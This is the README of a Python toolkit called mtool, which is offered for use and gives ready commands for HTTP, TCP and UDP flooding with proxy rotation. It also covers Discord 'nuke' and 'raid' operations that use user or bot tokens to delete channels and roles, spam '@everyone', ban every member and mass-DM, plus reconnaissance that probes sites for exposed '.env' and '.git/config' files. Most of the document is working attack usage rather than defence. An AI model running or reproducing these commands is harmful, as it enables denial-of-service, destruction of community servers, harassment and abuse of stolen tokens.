# mtool

Five drawers, one wire.

```
mtool/
├── __init__.py
├── __main__.py     CLI + argument surface
├── tui.py          full-screen terminal interface
├── net.py          clients, UA rotation, proxies, meter
├── flood.py        L7 http / L4 tcp / L4 udp load generation
├── discord.py      v10 REST: nuke, raid, dm, leave, rename, info
├── intel.py        osint (user/email/domain) + csint (org footprint)
├── opsec.py        persona, killswitch, metadata scrub, posture audit
└── requirements.txt
```

## Install

```bash
cd mtool
python -m venv .venv && . .venv/bin/activate
pip install -r requirements.txt
```

Optional system tools that unlock extra stages:

```bash
sudo apt install libimage-exiftool-perl gnupg dnscrypt-proxy
```

## tui

Bare `python -m mtool` launches the full-screen interface. Arrow keys move,
Enter opens, Esc goes back one level, everything is nested.

```
↑ ↓        move / change field
← →        cycle a choice, toggle
tab / ⇧tab next / previous field
enter      activate, or run when on [ Run ]
esc        one level back
ctrl-x     cancel the running task
ctrl-c     quit from anywhere
q          quit from the top menu
```

Main -> module -> form -> live output. The output pane streams stdout line by
line while the worker thread runs; `esc` returns to the form without killing
the job, `ctrl-x` sets the shared stop flag that every worker loop checks.

Forms validate before dispatch: numbers must parse, required fields must be
filled, and the first bad field gets focus. Secret fields mask their value.

## flood

```bash
# layer 7, 200 connections, 60 seconds, cache-busted per request
python -m mtool flood http https://target.example -t 200 -d 60

# POST with a body and rotating proxies
python -m mtool flood http https://target.example/api -t 150 -d 120 \
    -m POST -b '{"q":"x"}' --content-type application/json --proxies proxies.txt

# layer 4
python -m mtool flood tcp target.example:80 -t 300 -d 60
python -m mtool flood udp target.example:53 -t 50 -s 1200 -d 30
```

Proxies file accepts `host:port`, `http://host:port`, `socks5://host:port`.

## discord

Every command takes the raw token; `Bot ` prefix auto-detected. Works the
same for a selfbot/user token and a real bot token.

### interactive: pick a server, then nuke it

`python -m mtool` -> Discord -> **Pick server & nuke** -> paste token -> Enter.

The tool calls `GET /users/@me/guilds`, keeps every guild where the token is
owner, has ADMINISTRATOR, or has MANAGE_GUILD/MANAGE_CHANNELS, and shows them
sorted owner-first. Pick one with the arrows and you land on a config form
pre-filled with that guild id and token:

| field | meaning |
|---|---|
| Rename guild to | new server name (blank leaves it) |
| Spam message | exact text repeated in each new channel (blank = rotating set) |
| Role rename name | every role becomes this name |
| Rename roles | rename instead of delete |
| Create channels | how many channels to make |
| Messages per channel | how many times to send the spam text |
| Ban / Kick all | remove every member except the token holder |
| Concurrency | parallel requests |

It then runs in the live output pane. `ctrl-x` stops it.

### command line

```bash
# what can this token reach
python -m mtool discord guilds --token "$TOKEN"
python -m mtool discord guilds --tokens tokens.txt

# token not working? this names the reason
python -m mtool discord doctor --token "$TOKEN"

# will this account actually be allowed to write? run before nuking
python -m mtool discord check --token "$TOKEN" --guild 123456789
```

`doctor` reports four things in order: whether discord.com is reachable at all,
the token's shape (segment count, length), then the result of a `GET
/users/@me` in user mode and in bot mode, each with the raw HTTP status and
Discord's own error body.

### preflight

`nuke` and `check` prove reachability before anything destructive runs.

**Membership is the only hard gate.** If `GET /users/@me/guilds` does not
contain the target, nothing downstream can work, so it aborts and prints the
ids the account *can* see:

```
[nuke] account   nuke#2013 (bot) · in 1 guilds
[nuke] target    1575025354555396176
[nuke] ABORT — the API will refuse every write here
[nuke] guild id  '1575025354555396176'
[nuke]   · guild 1575025354555396176 is not in this bot token's guild list
[nuke] this account can actually reach:
[nuke]   1029384756102938475  My Real Server
[nuke] use one of those ids, or invite the account to the guild and retry
[nuke] nothing was changed.
```

**Permissions are discovered, never assumed.** The bitfield comes from
`GET /guilds/{id}` first, the guild list second. When Discord returns a
2xx without the field, the check stays open instead of refusing a plan that
may well succeed:

```
[nuke] account   nuke#2013 (bot) · in 1 guilds
[nuke] target    jvz's server  (1575025354555396176)
[nuke] note      guild metadata: 403 Missing Access (code 50001)
[nuke] perms     ADMINISTRATOR  (guild list)
```

A 403 on the metadata read while the guild list still contains the guild is
Discord being inconsistent, not a lack of access — it becomes a `note`, and
the run proceeds on list permissions.

`ADMINISTRATOR` grants every bit below it, so per-bit skipping only applies to
a plain member. A step the account provably cannot do is skipped by name:

```
[check] plan needs MANAGE_CHANNELS, BAN_MEMBERS — those steps will be
        skipped, the rest still runs
```

**The first refused write ends the run.** The guild rename doubles as a write
probe; a 401/403/404 there stops before any destructive step, so a server
that is saying no never gets hammered:

```
[nuke] rename -> 403 Missing Access (code 50001)
[nuke] the account cannot write to this guild — stopping before the destructive steps
[nuke] nothing was changed.
```

**Guild ids are normalised.** A bare id, a channel URL, a pasted invite link
or a value with zero-width characters all resolve to the same digits, and the
writes use that same id as the check did.

### token type

Every discord command takes `--mode auto|user|bot`, and the forms carry a
**Token type** selector with the same three choices.

- `auto` (default) — send the bare token; if Discord answers 401, retry once
  with `Bot ` prepended. Covers both kinds without you thinking about it.
- `user` — always bare. Use when you know it is a user token and want the
  failure to be unambiguous.
- `bot` — always `Bot `.

The account kind is reported from `GET /users/@me`, which returns
`"bot": true` for bot accounts. That is the authority; nothing is inferred.

```
[nuke] account   nuke#2013 (bot) · in 1 guilds
[nuke] target    jvz's server  (1575025354555396176)
[nuke] perms     ADMINISTRATOR  (GET /guilds/{id})
```

If a forced mode fails, the error names the alternative:

```
[check]   · token rejected: HTTP 401 {"message": "401: Unauthorized"} (forced user mode — try token type: bot)
```

### token handling

- **No discord.py.** mtool talks to the REST API with httpx. A `discord.py`
  install, any version, is never imported and cannot affect behaviour.
- **Bot tokens work without the prefix.** A bare bot token returns 401, so
  every request retries once with `Bot ` prepended before giving up.
- **Paste noise is stripped** — quotes, newlines, tabs, BOM, zero-width chars.
- **Bodies fail closed.** A Cloudflare HTML page, an error dict or a list
  where an object was expected is treated as empty, never iterated as a str.

```bash
# what does this token hold
python -m mtool discord info --token "$TOKEN"

# full destructive pass on a guild you control
python -m mtool discord nuke --token "$TOKEN" --guild 123456789 --all

# named config: custom spam text, rename guild, rename every role
python -m mtool discord nuke --token "$TOKEN" --guild 123456789 \
    --rename "nuked" --message "@everyone get clapped" \
    --rename-roles --role-name "nuked" \
    --channels --create 40 --spam 30 --ban --concurrency 8

# several accounts at once against the same guild
python -m mtool discord nuke --tokens tokens.txt --guild 123456789 --all

# granular
python -m mtool discord nuke --token "$TOKEN" --guild 123456789 \
    --channels --roles --create 40 --spam 30 --ban --concurrency 8

# multi-token join + message pass
python -m mtool discord raid --tokens tokens.txt \
    --invite discord.gg/abcdef --messages 25 --concurrency 4

# mass dm
python -m mtool discord dm --token "$TOKEN" --targets ids.txt --message "..."

# token hygiene
python -m mtool discord leave --token "$TOKEN"
python -m mtool discord rename --token "$TOKEN" --pattern "owned-{n}"
```

`--all` runs: rename guild, delete channels, delete roles, create 40,
30 messages each, webhook spam, ban everyone except the token holder.
`--rename-roles` is the non-destructive alternative to `--roles` and is
ignored when deletion is already requested.

## osint

```bash
python -m mtool osint user handle          # 41 sites
python -m mtool osint email a@b.com        # gravatar, MX, disposable, M365 tenant
python -m mtool osint domain example.com   # DNS, crt.sh, headers
```

## csint

```bash
python -m mtool csint org example.com
```

Output: subdomain inventory, live host sample, tech fingerprint, exposure
file checks (`/.env`, `/.git/config`, `/actuator/env`, ...), email pattern
guesses, and a ten-dork search set.

## opsec

```bash
python -m mtool opsec identity --out persona      # persona + PGP keypair
python -m mtool opsec killswitch --out wgkill     # iptables scripts
python -m mtool opsec scrub ~/Pictures            # strip all metadata
python -m mtool opsec audit                       # host posture
```

Killswitch usage:

```bash
sudo ./wgkill/killswitch-on.sh wg0 51820 203.0.113.7
sudo ./wgkill/killswitch-off.sh
```

## saved settings

Every form remembers what you entered. Submit once and the next time that form
opens, it is already filled in. Change a field, submit, and the change is what
you get next time.

```
~/.config/mtool/settings.json     (0600, may contain tokens)
python -m mtool settings show
python -m mtool settings reset
```

Fields that must come from the picker — guild id, token — are marked volatile
and are never overwritten from disk, so choosing a server always wins over a
stale saved id.

## Notes

- `osint user` sites that answer 200 for everything (tiktok, pinterest) are
  checked by body marker where one exists; a 200 with no marker is a weak hit.
- `flood` needs a target that tolerates the load. Throughput is bounded by
  the local NIC and the path, not by thread count past a few hundred.
- `discord nuke` needs Manage Channels and Ban Members on the guild.
- Every destructive command is wrapped in a concurrency semaphore so the
  client does not burn its own bucket; 429s are honoured, not ignored.
